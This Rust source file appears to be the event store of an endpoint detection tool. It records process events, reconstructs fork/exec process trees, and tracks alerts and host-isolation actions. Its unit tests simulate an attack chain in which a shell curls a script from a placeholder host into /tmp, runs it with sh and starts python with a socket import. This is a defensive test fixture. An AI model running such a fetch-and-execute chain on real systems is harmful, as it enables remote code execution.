use std::path::Path;

use anyhow::Result;
use chrono::{DateTime, Utc};
use nightjar_proto::{Action, ActionResult, Batch, Body, Event, Process};
use rusqlite::{Connection, OptionalExtension, params};
use serde::Serialize;

const SCHEMA: &str = r#"
PRAGMA auto_vacuum = INCREMENTAL;
PRAGMA journal_mode = WAL;
PRAGMA synchronous = NORMAL;
PRAGMA foreign_keys = ON;

CREATE TABLE IF NOT EXISTS hosts (
    name TEXT PRIMARY KEY,
    os TEXT NOT NULL,
    agent_version TEXT NOT NULL,
    first_seen TEXT NOT NULL,
    last_seen TEXT NOT NULL,
    events INTEGER NOT NULL DEFAULT 0,
    isolated INTEGER NOT NULL DEFAULT 0
);

CREATE TABLE IF NOT EXISTS events (
    id INTEGER PRIMARY KEY,
    host TEXT NOT NULL,
    session TEXT NOT NULL,
    seq INTEGER NOT NULL,
    time TEXT NOT NULL,
    kind TEXT NOT NULL,
    actor TEXT NOT NULL,
    target TEXT,
    body TEXT NOT NULL,
    UNIQUE (host, session, seq)
);
CREATE INDEX IF NOT EXISTS events_host_time ON events (host, time);
CREATE INDEX IF NOT EXISTS events_actor ON events (host, actor);

CREATE TABLE IF NOT EXISTS processes (
    host TEXT NOT NULL,
    key TEXT NOT NULL,
    pid INTEGER NOT NULL,
    ppid INTEGER NOT NULL,
    parent TEXT,
    path TEXT NOT NULL,
    args TEXT,
    cwd TEXT,
    uid INTEGER NOT NULL,
    euid INTEGER NOT NULL,
    signing_id TEXT,
    team_id TEXT,
    platform INTEGER NOT NULL,
    started TEXT,
    exited TEXT,
    status INTEGER,
    exec_from TEXT,
    replaced_by TEXT,
    PRIMARY KEY (host, key)
);
CREATE INDEX IF NOT EXISTS processes_parent ON processes (host, parent);

CREATE TABLE IF NOT EXISTS alerts (
    id INTEGER PRIMARY KEY,
    host TEXT NOT NULL,
    rule TEXT NOT NULL,
    title TEXT NOT NULL,
    severity TEXT NOT NULL,
    tactic TEXT,
    technique TEXT,
    time TEXT NOT NULL,
    process TEXT NOT NULL,
    events TEXT NOT NULL,
    summary TEXT NOT NULL,
    status TEXT NOT NULL DEFAULT 'open'
);
CREATE INDEX IF NOT EXISTS alerts_host ON alerts (host, time);

CREATE TABLE IF NOT EXISTS actions (
    id INTEGER PRIMARY KEY,
    host TEXT NOT NULL,
    body TEXT NOT NULL,
    requested TEXT NOT NULL,
    delivered TEXT,
    result TEXT,
    ok INTEGER
);
"#;

pub struct Store {
    db: Connection,
}

#[derive(Debug, Serialize, PartialEq)]
pub struct HostRow {
    pub name: String,
    pub os: String,
    pub agent_version: String,
    pub first_seen: String,
    pub last_seen: String,
    pub events: i64,
    pub isolated: bool,
    pub open_alerts: i64,
}

#[derive(Debug, Clone, Serialize, PartialEq)]
pub struct ProcRow {
    pub key: String,
    pub pid: i32,
    pub ppid: i32,
    pub parent: Option<String>,
    pub path: String,
    pub args: Vec<String>,
    pub cwd: Option<String>,
    pub uid: u32,
    pub euid: u32,
    pub signing_id: Option<String>,
    pub team_id: Option<String>,
    pub platform: bool,
    pub started: Option<String>,
    pub exited: Option<String>,
    pub status: Option<i32>,
    pub exec_from: Option<String>,
    pub replaced_by: Option<String>,
}

#[derive(Debug, Serialize)]
pub struct TreeNode {
    #[serde(flatten)]
    pub proc: ProcRow,
    /// Earlier images of the same pid that exec'd into this one, oldest first.
    pub exec_chain: Vec<String>,
    pub children: Vec<TreeNode>,
}

#[derive(Debug, Serialize)]
pub struct Tree {
    pub ancestors: Vec<ProcRow>,
    pub root: TreeNode,
}

#[derive(Debug, Serialize)]
pub struct AlertRow {
    pub id: i64,
    pub host: String,
    pub rule: String,
    pub title: String,
    pub severity: String,
    pub tactic: Option<String>,
    pub techniques: Vec<String>,
    pub time: String,
    pub process: String,
    pub events: Vec<i64>,
    pub summary: String,
    pub status: String,
}

pub struct Ingested {
    pub accepted: Vec<(i64, Event)>,
    pub duplicates: usize,
}

impl Store {
    pub fn db(&self) -> &Connection {
        &self.db
    }

    pub fn open(path: &Path) -> Result<Self> {
        let db = Connection::open(path)?;
        db.execute_batch(SCHEMA)?;
        db.execute_batch(crate::incidents::SCHEMA)?;
        Ok(Self { db })
    }

    #[cfg(test)]
    pub fn memory() -> Result<Self> {
        let db = Connection::open_in_memory()?;
        db.execute_batch(SCHEMA)?;
        db.execute_batch(crate::incidents::SCHEMA)?;
        Ok(Self { db })
    }

    pub fn ingest(&mut self, b: &Batch) -> Result<Ingested> {
        let tx = self.db.transaction()?;
        let now = Utc::now().to_rfc3339();
        tx.execute(
            "INSERT INTO hosts (name, os, agent_version, first_seen, last_seen) VALUES (?1, ?2, ?3, ?4, ?4)
             ON CONFLICT (name) DO UPDATE SET os = ?2, agent_version = ?3, last_seen = ?4",
            params![b.host, b.os, b.agent_version, now],
        )?;
        let mut accepted = Vec::new();
        let mut duplicates = 0;
        {
            let mut ins = tx.prepare_cached(
                "INSERT OR IGNORE INTO events (host, session, seq, time, kind, actor, target, body)
                 VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8)",
            )?;
            for ev in &b.events {
                let target = target_of(&ev.body).map(|p| p.key.0.clone());
                let n = ins.execute(params![
                    b.host,
                    b.session,
                    ev.seq as i64,
                    ev.time.to_rfc3339(),
                    ev.body.kind(),
                    ev.actor.key.0,
                    target,
                    serde_json::to_string(ev)?
                ])?;
                if n == 0 {
                    duplicates += 1;
                    continue;
                }
                accepted.push((tx.last_insert_rowid(), ev.clone()));
            }
        }
        for (_, ev) in &accepted {
            apply_to_process_table(&tx, &b.host, ev)?;
        }
        tx.execute("UPDATE hosts SET events = events + ?2 WHERE name = ?1", params![b.host, accepted.len() as i64])?;
        tx.commit()?;
        Ok(Ingested { accepted, duplicates })
    }

    pub fn insert_alert(&self, a: &nightjar_detect::Alert) -> Result<i64> {
        self.db.execute(
            "INSERT INTO alerts (host, rule, title, severity, tactic, technique, time, process, events, summary)
             VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10)",
            params![
                a.host,
                a.rule,
                a.title,
                serde_json::to_value(a.severity)?.as_str().unwrap_or("low"),
                a.tactic,
                serde_json::to_string(&a.techniques)?,
                a.time.to_rfc3339(),
                a.process,
                serde_json::to_string(&a.events)?,
                a.summary
            ],
        )?;
        Ok(self.db.last_insert_rowid())
    }

    pub fn alerts(&self, host: Option<&str>, status: Option<&str>, limit: usize) -> Result<Vec<AlertRow>> {
        let mut st = self.db.prepare(
            "SELECT id, host, rule, title, severity, tactic, technique, time, process, events, summary, status FROM alerts
             WHERE (?1 IS NULL OR host = ?1) AND (?2 IS NULL OR status = ?2) ORDER BY time DESC, id DESC LIMIT ?3",
        )?;
        let rows = st.query_map(params![host, status, limit as i64], |r| {
            let tech: String = r.get(6)?;
            let evs: String = r.get(9)?;
            Ok(AlertRow {
                id: r.get(0)?,
                host: r.get(1)?,
                rule: r.get(2)?,
                title: r.get(3)?,
                severity: r.get(4)?,
                tactic: r.get(5)?,
                techniques: serde_json::from_str(&tech).unwrap_or_default(),
                time: r.get(7)?,
                process: r.get(8)?,
                events: serde_json::from_str(&evs).unwrap_or_default(),
                summary: r.get(10)?,
                status: r.get(11)?,
            })
        })?;
        Ok(rows.collect::<Result<_, _>>()?)
    }

    pub fn set_alert_status(&self, id: i64, status: &str) -> Result<bool> {
        Ok(self.db.execute("UPDATE alerts SET status = ?2 WHERE id = ?1", params![id, status])? == 1)
    }

    pub fn events_by_id(&self, ids: &[i64]) -> Result<Vec<Event>> {
        let mut st = self.db.prepare_cached("SELECT body FROM events WHERE id = ?1")?;
        let mut out = Vec::new();
        for id in ids {
            if let Some(b) = st.query_row([id], |r| r.get::<_, String>(0)).optional()? {
                out.push(serde_json::from_str(&b)?);
            }
        }
        Ok(out)
    }

    pub fn hosts(&self) -> Result<Vec<HostRow>> {
        let mut st = self.db.prepare(
            "SELECT h.name, h.os, h.agent_version, h.first_seen, h.last_seen, h.events, h.isolated,
                    (SELECT COUNT(*) FROM alerts a WHERE a.host = h.name AND a.status = 'open')
             FROM hosts h ORDER BY h.name",
        )?;
        let rows = st.query_map([], |r| {
            Ok(HostRow {
                name: r.get(0)?,
                os: r.get(1)?,
                agent_version: r.get(2)?,
                first_seen: r.get(3)?,
                last_seen: r.get(4)?,
                events: r.get(5)?,
                isolated: r.get::<_, i64>(6)? != 0,
                open_alerts: r.get(7)?,
            })
        })?;
        Ok(rows.collect::<Result<_, _>>()?)
    }

    pub fn process(&self, host: &str, key: &str) -> Result<Option<ProcRow>> {
        Ok(self
            .db
            .query_row(&format!("SELECT {PROC_COLS} FROM processes WHERE host = ?1 AND key = ?2"), params![host, key], proc_row)
            .optional()?)
    }

    /// Exec'd images are skipped here: they share a parent with the fork child they replaced
    /// and are reached through `final_image` instead, so each process appears once.
    fn children(&self, host: &str, key: &str) -> Result<Vec<ProcRow>> {
        let mut st = self.db.prepare_cached(&format!(
            "SELECT {PROC_COLS} FROM processes WHERE host = ?1 AND parent = ?2 AND exec_from IS NULL ORDER BY started, key"
        ))?;
        let rows = st.query_map(params![host, key], proc_row)?;
        Ok(rows.collect::<Result<_, _>>()?)
    }

    /// Follows exec replacements forward, so a fork child that became `curl` shows as `curl`.
    fn final_image(&self, host: &str, mut row: ProcRow) -> Result<(ProcRow, Vec<String>)> {
        let mut chain = Vec::new();
        while let Some(next) = row.replaced_by.clone() {
            let Some(n) = self.process(host, &next)? else { break };
            chain.push(row.path.clone());
            row = n;
            if chain.len() > 64 {
                break;
            }
        }
        Ok((row, chain))
    }

    pub fn tree(&self, host: &str, key: &str, depth: usize) -> Result<Option<Tree>> {
        let Some(start) = self.process(host, key)? else { return Ok(None) };
        let mut ancestors = Vec::new();
        let mut cur = start.parent.clone();
        while let Some(k) = cur {
            let Some(p) = self.process(host, &k)? else { break };
            cur = p.parent.clone();
            ancestors.push(p);
            if ancestors.len() > 64 {
                break;
            }
        }
        ancestors.reverse();
        let (start, chain) = self.final_image(host, start)?;
        Ok(Some(Tree { ancestors, root: self.subtree(host, start, chain, depth)? }))
    }

    fn subtree(&self, host: &str, proc: ProcRow, exec_chain: Vec<String>, depth: usize) -> Result<TreeNode> {
        let mut children = Vec::new();
        if depth > 0 {
            let mut keys = vec![proc.key.clone()];
            let mut prev = proc.exec_from.clone();
            while let Some(k) = prev {
                if keys.contains(&k) || keys.len() > 64 {
                    break;
                }
                prev = self.process(host, &k)?.and_then(|p| p.exec_from);
                keys.push(k);
            }
            for k in keys {
                for c in self.children(host, &k)? {
                    let (img, chain) = self.final_image(host, c)?;
                    children.push(self.subtree(host, img, chain, depth - 1)?);
                }
            }
        }
        Ok(TreeNode { proc, exec_chain, children })
    }

    pub fn events_for(&self, host: &str, key: &str, limit: usize) -> Result<Vec<Event>> {
        let mut st =
            self.db.prepare("SELECT body FROM events WHERE host = ?1 AND (actor = ?2 OR target = ?2) ORDER BY time, id LIMIT ?3")?;
        let rows = st.query_map(params![host, key, limit as i64], |r| r.get::<_, String>(0))?;
        rows.map(|b| Ok(serde_json::from_str(&b?)?)).collect()
    }

    pub fn recent_events(&self, host: &str, kind: Option<&str>, since: Option<DateTime<Utc>>, limit: usize) -> Result<Vec<Event>> {
        let mut st = self.db.prepare(
            "SELECT body FROM events WHERE host = ?1 AND (?2 IS NULL OR kind = ?2) AND (?3 IS NULL OR time >= ?3)
             ORDER BY time DESC, id DESC LIMIT ?4",
        )?;
        let rows = st.query_map(params![host, kind, since.map(|s| s.to_rfc3339()), limit as i64], |r| r.get::<_, String>(0))?;
        rows.map(|b| Ok(serde_json::from_str(&b?)?)).collect()
    }

    pub fn host_exists(&self, host: &str) -> Result<bool> {
        Ok(self.db.query_row("SELECT 1 FROM hosts WHERE name = ?1", [host], |_| Ok(())).optional()?.is_some())
    }

    /// The start time Endpoint Security reported for a process image, taken from the events
    /// themselves because the `started` column holds the exec time for exec'd images.
    pub fn process_start_time(&self, host: &str, key: &str) -> Result<Option<DateTime<Utc>>> {
        for ev in self.events_for(host, key, 50)? {
            let found = std::iter::once(&ev.actor).chain(target_of(&ev.body)).find(|p| p.key.0 == key);
            if let Some(t) = found.and_then(|p| p.start_time) {
                return Ok(Some(t));
            }
        }
        Ok(None)
    }

    /// `make` receives the new row id so the stored body carries it.
    pub fn queue_action(&mut self, host: &str, make: impl FnOnce(i64) -> Action) -> Result<i64> {
        let tx = self.db.transaction()?;
        tx.execute("INSERT INTO actions (host, body, requested) VALUES (?1, '{}', ?2)", params![host, Utc::now().to_rfc3339()])?;
        let id = tx.last_insert_rowid();
        tx.execute("UPDATE actions SET body = ?2 WHERE id = ?1", params![id, serde_json::to_string(&make(id))?])?;
        tx.commit()?;
        Ok(id)
    }

    /// Marks every pending action for the host delivered and returns them, oldest first.
    pub fn take_pending_actions(&mut self, host: &str) -> Result<Vec<Action>> {
        let tx = self.db.transaction()?;
        let bodies: Vec<String> = {
            let mut st = tx.prepare("SELECT body FROM actions WHERE host = ?1 AND delivered IS NULL ORDER BY id")?;
            st.query_map([host], |r| r.get(0))?.collect::<Result<_, _>>()?
        };
        tx.execute("UPDATE actions SET delivered = ?2 WHERE host = ?1 AND delivered IS NULL", params![host, Utc::now().to_rfc3339()])?;
        tx.commit()?;
        bodies.iter().map(|b| Ok(serde_json::from_str(b)?)).collect()
    }

    pub fn actions(&self, host: &str, limit: usize) -> Result<Vec<ActionRow>> {
        let mut st = self.db.prepare(
            "SELECT id, host, body, requested, delivered, result, ok FROM actions WHERE host = ?1 ORDER BY id DESC LIMIT ?2",
        )?;
        let rows = st.query_map(params![host, limit as i64], |r| {
            let body: String = r.get(2)?;
            Ok(ActionRow {
                id: r.get(0)?,
                host: r.get(1)?,
                action: serde_json::from_str(&body).unwrap_or(serde_json::Value::Null),
                requested: r.get(3)?,
                delivered: r.get(4)?,
                result: r.get(5)?,
                ok: r.get::<_, Option<i64>>(6)?.map(|v| v != 0),
            })
        })?;
        Ok(rows.collect::<Result<_, _>>()?)
    }

    /// Records the agent's report once. On success an isolate or release also flips the
    /// host's isolated flag, so the flag only ever reflects what the agent confirmed.
    pub fn record_action_result(&mut self, id: i64, res: &ActionResult) -> Result<ResultOutcome> {
        let tx = self.db.transaction()?;
        let row: Option<(String, String, Option<String>, Option<String>)> = tx
            .query_row("SELECT host, body, delivered, result FROM actions WHERE id = ?1", [id], |r| {
                Ok((r.get(0)?, r.get(1)?, r.get(2)?, r.get(3)?))
            })
            .optional()?;
        let Some((host, body, delivered, result)) = row else { return Ok(ResultOutcome::NotFound) };
        if delivered.is_none() {
            return Ok(ResultOutcome::NotDelivered);
        }
        if result.is_some() {
            return Ok(ResultOutcome::AlreadyRecorded);
        }
        tx.execute("UPDATE actions SET result = ?2, ok = ?3 WHERE id = ?1", params![id, res.message, res.ok as i64])?;
        if res.ok {
            let isolated = match serde_json::from_str::<Action>(&body)? {
                Action::IsolateHost { .. } => Some(1),
                Action::ReleaseHost { .. } => Some(0),
                _ => None,
            };
            if let Some(v) = isolated {
                tx.execute("UPDATE hosts SET isolated = ?2 WHERE name = ?1", params![host, v])?;
            }
        }
        tx.commit()?;
        Ok(ResultOutcome::Recorded)
    }
}

#[derive(Debug, Serialize, PartialEq)]
pub struct ActionRow {
    pub id: i64,
    pub host: String,
    pub action: serde_json::Value,
    pub requested: String,
    pub delivered: Option<String>,
    pub result: Option<String>,
    pub ok: Option<bool>,
}

#[derive(Debug, PartialEq)]
pub enum ResultOutcome {
    Recorded,
    NotFound,
    NotDelivered,
    AlreadyRecorded,
}

const PROC_COLS: &str = "key, pid, ppid, parent, path, args, cwd, uid, euid, signing_id, team_id, platform, started, exited, status, exec_from, replaced_by";

fn proc_row(r: &rusqlite::Row) -> rusqlite::Result<ProcRow> {
    let args: Option<String> = r.get(5)?;
    Ok(ProcRow {
        key: r.get(0)?,
        pid: r.get(1)?,
        ppid: r.get(2)?,
        parent: r.get(3)?,
        path: r.get(4)?,
        args: args.and_then(|a| serde_json::from_str(&a).ok()).unwrap_or_default(),
        cwd: r.get(6)?,
        uid: r.get(7)?,
        euid: r.get(8)?,
        signing_id: r.get(9)?,
        team_id: r.get(10)?,
        platform: r.get::<_, i64>(11)? != 0,
        started: r.get(12)?,
        exited: r.get(13)?,
        status: r.get(14)?,
        exec_from: r.get(15)?,
        replaced_by: r.get(16)?,
    })
}

pub fn target_of(b: &Body) -> Option<&Process> {
    match b {
        Body::Exec { target, .. }
        | Body::Signal { target, .. }
        | Body::ProcessAccess { target, .. }
        | Body::RemoteThread { target, .. } => Some(target),
        Body::Fork { child } => Some(child),
        _ => None,
    }
}

fn upsert(tx: &rusqlite::Transaction, host: &str, p: &Process) -> Result<()> {
    tx.prepare_cached(
        "INSERT INTO processes (host, key, pid, ppid, parent, path, uid, euid, signing_id, team_id, platform, started)
         VALUES (?1, ?2, ?3, ?4, ?5, ?6, ?7, ?8, ?9, ?10, ?11, ?12)
         ON CONFLICT (host, key) DO UPDATE SET
            parent = COALESCE(parent, excluded.parent),
            signing_id = COALESCE(signing_id, excluded.signing_id),
            team_id = COALESCE(team_id, excluded.team_id),
            started = COALESCE(started, excluded.started)",
    )?
    .execute(params![
        host,
        p.key.0,
        p.pid,
        p.ppid,
        p.parent.as_ref().map(|k| &k.0),
        p.path,
        p.uid,
        p.euid,
        p.signing.signing_id,
        p.signing.team_id,
        p.signing.platform_binary as i64,
        p.start_time.map(|t| t.to_rfc3339()),
    ])?;
    Ok(())
}

fn apply_to_process_table(tx: &rusqlite::Transaction, host: &str, ev: &Event) -> Result<()> {
    upsert(tx, host, &ev.actor)?;
    match &ev.body {
        // Linux keeps the key across exec, so the new image replaces the row instead of linking to it.
        Body::Exec { target, args, cwd, .. } if target.key == ev.actor.key => {
            tx.prepare_cached(
                "UPDATE processes SET path = ?3, args = ?4, cwd = ?5, uid = ?6, euid = ?7 WHERE host = ?1 AND key = ?2",
            )?
            .execute(params![
                host,
                target.key.0,
                target.path,
                serde_json::to_string(args)?,
                cwd,
                target.uid,
                target.euid
            ])?;
        }
        Body::Exec { target, args, cwd, .. } => {
            upsert(tx, host, target)?;
            tx.prepare_cached("UPDATE processes SET args = ?3, cwd = ?4, exec_from = ?5, started = ?6 WHERE host = ?1 AND key = ?2")?
                .execute(params![host, target.key.0, serde_json::to_string(args)?, cwd, ev.actor.key.0, ev.time.to_rfc3339()])?;
            tx.prepare_cached("UPDATE processes SET replaced_by = ?3 WHERE host = ?1 AND key = ?2")?.execute(params![
                host,
                ev.actor.key.0,
                target.key.0
            ])?;
        }
        Body::Fork { child } => upsert(tx, host, child)?,
        Body::Exit { status, .. } => {
            tx.prepare_cached("UPDATE processes SET exited = ?3, status = ?4 WHERE host = ?1 AND key = ?2")?.execute(params![
                host,
                ev.actor.key.0,
                ev.time.to_rfc3339(),
                status
            ])?;
        }
        other => {
            if let Some(t) = target_of(other) {
                upsert(tx, host, t)?;
            }
        }
    }
    Ok(())
}

#[cfg(test)]
pub mod testkit {
    use chrono::{DateTime, Utc};
    use nightjar_proto::{Body, Event, ProcKey, Process, Signing};

    pub fn proc(pid: i32, ver: u64, path: &str, parent: Option<(i32, u64)>) -> Process {
        Process {
            key: ProcKey::new(pid, ver),
            pid,
            ppid: parent.map(|p| p.0).unwrap_or(0),
            parent: parent.map(|(p, v)| ProcKey::new(p, v)),
            responsible: None,
            path: path.into(),
            uid: 501,
            euid: 501,
            start_time: None,
            tty: None,
            signing: Signing::default(),
        }
    }

    pub struct Script {
        pub host: String,
        pub events: Vec<Event>,
        t: i64,
    }

    impl Script {
        pub fn new(host: &str) -> Self {
            Self { host: host.into(), events: vec![], t: 1_766_000_000 }
        }
        pub fn push(&mut self, actor: &Process, body: Body) -> &mut Self {
            self.t += 1;
            let seq = self.events.len() as u64;
            self.events.push(Event {
                host: self.host.clone(),
                seq,
                time: DateTime::<Utc>::from_timestamp(self.t, 0).unwrap(),
                actor: actor.clone(),
                body,
            });
            self
        }
        /// fork then exec, the way a shell launches a command.
        pub fn spawn(&mut self, parent: &Process, pid: i32, path: &str, args: &[&str]) -> Process {
            let child = proc(pid, 1, &parent.path, Some((parent.pid, key_ver(parent))));
            let img = proc(pid, 2, path, Some((parent.pid, key_ver(parent))));
            self.push(parent, Body::Fork { child: child.clone() });
            self.push(
                &child,
                Body::Exec {
                    target: img.clone(),
                    args: args.iter().map(|s| s.to_string()).collect(),
                    cwd: Some("/tmp".into()),
                    script: None,
                },
            );
            img
        }
        pub fn batch(&self, session: &str) -> nightjar_proto::Batch {
            nightjar_proto::Batch {
                host: self.host.clone(),
                session: session.into(),
                os: "macos".into(),
                agent_version: "test".into(),
                events: self.events.clone(),
            }
        }
    }

    pub fn key_ver(p: &Process) -> u64 {
        p.key.0.rsplit('.').next().unwrap().parse().unwrap()
    }
}

#[cfg(test)]
mod tests {
    use super::testkit::*;
    use super::*;

    fn names(n: &TreeNode) -> String {
        let me = n.proc.path.rsplit('/').next().unwrap().to_string();
        if n.children.is_empty() { me } else { format!("{me}({})", n.children.iter().map(names).collect::<Vec<_>>().join(",")) }
    }

    fn attack() -> Script {
        let mut s = Script::new("mac-1");
        let term = proc(500, 1, "/System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal", Some((1, 1)));
        let zsh = s.spawn(&term, 600, "/bin/zsh", &["-zsh"]);
        s.spawn(&zsh, 601, "/usr/bin/curl", &["curl", "-fsSL", "http://x.invalid/a.sh", "-o", "/tmp/a.sh"]);
        let sh = s.spawn(&zsh, 602, "/bin/sh", &["sh", "/tmp/a.sh"]);
        let py = s.spawn(&sh, 603, "/usr/bin/python3", &["python3", "-c", "import socket"]);
        s.push(&py, Body::Exit { status: 0, signal: None });
        s
    }

    #[test]
    fn tree_collapses_fork_exec_pairs_and_keeps_order() {
        let mut st = Store::memory().unwrap();
        let s = attack();
        let r = st.ingest(&s.batch("a")).unwrap();
        assert_eq!(r.accepted.len(), s.events.len());

        let t = st.tree("mac-1", "600.2", 6).unwrap().unwrap();
        assert_eq!(names(&t.root), "zsh(curl,sh(python3))");
        assert!(t.root.exec_chain.is_empty(), "starting at the final image has nothing before it");
        let py = &t.root.children[1].children[0];
        assert_eq!(py.proc.args, vec!["python3", "-c", "import socket"]);
        assert_eq!(py.proc.status, Some(0));
        assert!(py.proc.exited.is_some());

        let from_leaf = st.tree("mac-1", "603.2", 1).unwrap().unwrap();
        let chain: Vec<_> = from_leaf.ancestors.iter().map(|p| p.key.as_str()).collect();
        assert_eq!(chain, vec!["500.1", "600.2", "602.2"], "ancestors are the images that launched the leaf");
    }

    #[test]
    fn exec_that_keeps_its_key_updates_the_row_in_place() {
        let mut st = Store::memory().unwrap();
        let mut s = Script::new("linux-1");
        let bash = proc(700, 9, "/usr/bin/bash", Some((1, 1)));
        let child = proc(701, 9, "/usr/bin/bash", Some((700, 9)));
        let img = proc(701, 9, "/usr/bin/curl", Some((700, 9)));
        s.push(&bash, Body::Fork { child: child.clone() });
        s.push(&child, Body::Exec { target: img, args: vec!["curl".into(), "-s".into()], cwd: None, script: None });
        st.ingest(&s.batch("a")).unwrap();

        let row = st.process("linux-1", "701.9").unwrap().unwrap();
        assert_eq!((row.path.as_str(), row.exec_from, row.replaced_by), ("/usr/bin/curl", None, None));
        let t = st.tree("linux-1", "700.9", 4).unwrap().unwrap();
        assert_eq!(names(&t.root), "bash(curl)");
    }

    #[test]
    fn fork_child_resolves_to_its_exec_image() {
        let mut st = Store::memory().unwrap();
        st.ingest(&attack().batch("a")).unwrap();
        let t = st.tree("mac-1", "601.1", 1).unwrap().unwrap();
        assert_eq!(t.root.proc.path, "/usr/bin/curl");
        assert_eq!(t.root.exec_chain, vec!["/bin/zsh"]);
    }

    #[test]
    fn resend_is_deduplicated_but_new_session_is_not() {
        let mut st = Store::memory().unwrap();
        let s = attack();
        st.ingest(&s.batch("a")).unwrap();
        let again = st.ingest(&s.batch("a")).unwrap();
        assert_eq!((again.accepted.len(), again.duplicates), (0, s.events.len()));
        let restarted = st.ingest(&s.batch("b")).unwrap();
        assert_eq!(restarted.accepted.len(), s.events.len());
        let h = st.hosts().unwrap();
        assert_eq!(h[0].events as usize, 2 * s.events.len());
        let t = st.tree("mac-1", "600.2", 6).unwrap().unwrap();
        assert_eq!(names(&t.root), "zsh(curl,sh(python3))", "replayed events must not duplicate nodes");
    }

    #[test]
    fn events_for_a_process_include_ones_where_it_is_the_target() {
        let mut st = Store::memory().unwrap();
        st.ingest(&attack().batch("a")).unwrap();
        let kinds: Vec<_> = st.events_for("mac-1", "603.2", 10).unwrap().iter().map(|e| e.body.kind()).collect();
        assert_eq!(kinds, vec!["exec", "exit"]);
        assert!(st.tree("mac-1", "999.9", 2).unwrap().is_none());
    }
}

/// Gives the detection engine the server's memory of processes it has not seen this run.
pub struct StoreLineage<'a>(pub &'a Store);

impl nightjar_detect::Lineage for StoreLineage<'_> {
    fn lookup(&self, host: &str, key: &str) -> Option<nightjar_detect::ProcInfo> {
        let p = self.0.process(host, key).ok().flatten()?;
        Some(nightjar_detect::ProcInfo {
            unsigned: p.signing_id.is_none(),
            key: p.key,
            parent: p.parent,
            path: p.path,
            args: p.args,
            signing_id: p.signing_id,
            team_id: p.team_id,
            platform: p.platform,
            uid: p.uid,
        })
    }
}
